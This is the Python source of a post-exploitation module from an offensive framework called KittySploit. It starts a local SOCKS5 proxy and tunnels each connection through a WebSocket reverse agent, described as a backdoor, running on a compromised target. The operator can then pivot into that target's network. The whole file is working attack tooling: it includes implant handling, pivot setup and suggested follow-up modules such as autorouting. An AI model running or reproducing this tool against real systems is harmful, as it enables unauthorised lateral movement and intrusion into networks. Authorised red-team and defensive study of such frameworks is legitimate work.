#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""SOCKS5 pivot on the operator host, relayed through the WebSocket reverse agent."""

from __future__ import annotations

import threading
import time

from kittysploit import *
from lib.post.websocket.session import WebSocketSessionMixin
from lib.post.websocket.socks_bridge import WebSocketSocksBridge


class Module(Post, WebSocketSessionMixin):
    __info__ = {
        "name": "WebSocket SOCKS Over Session",
        "description": (
            "Bind a local SOCKS5 proxy and bridge each connection over the WebSocket "
            "session (~KS~socks tunnel; requires an updated ws_agent from "
            "backdoors/multi/websocket_reverse_agent_pack)."
        ),
        "author": "KittySploit Team",
        "session_type": SessionType.WEBSOCKET,
        "tags": ["websocket", "pivot", "socks", "tunnel", "post"],
        "references": ["https://datatracker.ietf.org/doc/html/rfc1928"],
        "agent": {
            "risk": "critical",
            "approval_required": True,
            "effects": ["network_pivot"],
            "chain": {
                "consumes_capabilities": ["websocket"],
                "suggested_followups": [
                    "post/websocket/gather/transport_log_tail",
                    "post/shell/multi/manage/pivot_autoroute",
                ],
            },
        },
    }

    bind_host = OptString("127.0.0.1", "Local SOCKS bind address", False)
    bind_port = OptPort(11080, "Local SOCKS port", False)
    duration = OptInteger(
        120,
        "Seconds to keep the SOCKS listener active (0 = until interrupt)",
        False,
    )
    dry_run = OptBool(False, "Print plan only", False)

    def run(self):
        if not self._ws_session():
            print_error("WebSocket session not found")
            return False
        if not self.transport_is_alive():
            print_error("Transport is not connected — try post/websocket/gather/wait_reconnect")
            return False

        host = str(self.bind_host or "127.0.0.1").strip()
        port = int(self.bind_port or 11080)
        duration = int(self.duration or 120)

        print_info("=" * 80)
        print_status("WebSocket SOCKS pivot")
        print_info(f"  Local SOCKS: socks5://{host}:{port}")
        print_info("  Each CONNECT opens TCP on the implant via ~KS~socks tunnel frames")
        print_warning("Copy a freshly generated ws_agent.py to the target if pivot commands fail")

        if self.dry_run:
            print_warning("dry_run — not starting listener")
            return True

        try:
            conn = self.open_websocket()
        except RuntimeError as exc:
            print_error(str(exc))
            return False

        inner = self._unwrap_transport(conn)
        if not hasattr(inner, "_recv_queue"):
            print_error("This session transport does not support WebSocket SOCKS bridging")
            return False

        send_lock = threading.Lock()
        bridge = WebSocketSocksBridge(inner, bind_host=host, bind_port=port, send_lock=send_lock)
        if not bridge.start():
            print_error(f"Could not bind SOCKS on {host}:{port}")
            return False

        print_success(f"SOCKS5 listening on {bridge.listen_addr}")
        print_info("Example: set HTTP_PROXY=socks5://127.0.0.1:{port} or proxychains")

        try:
            if duration <= 0:
                while True:
                    time.sleep(1.0)
            else:
                end = time.time() + duration
                while time.time() < end:
                    time.sleep(0.5)
        except KeyboardInterrupt:
            print_status("Stopping WebSocket SOCKS pivot...")

        bridge.stop()
        print_success("WebSocket SOCKS pivot stopped")
        return True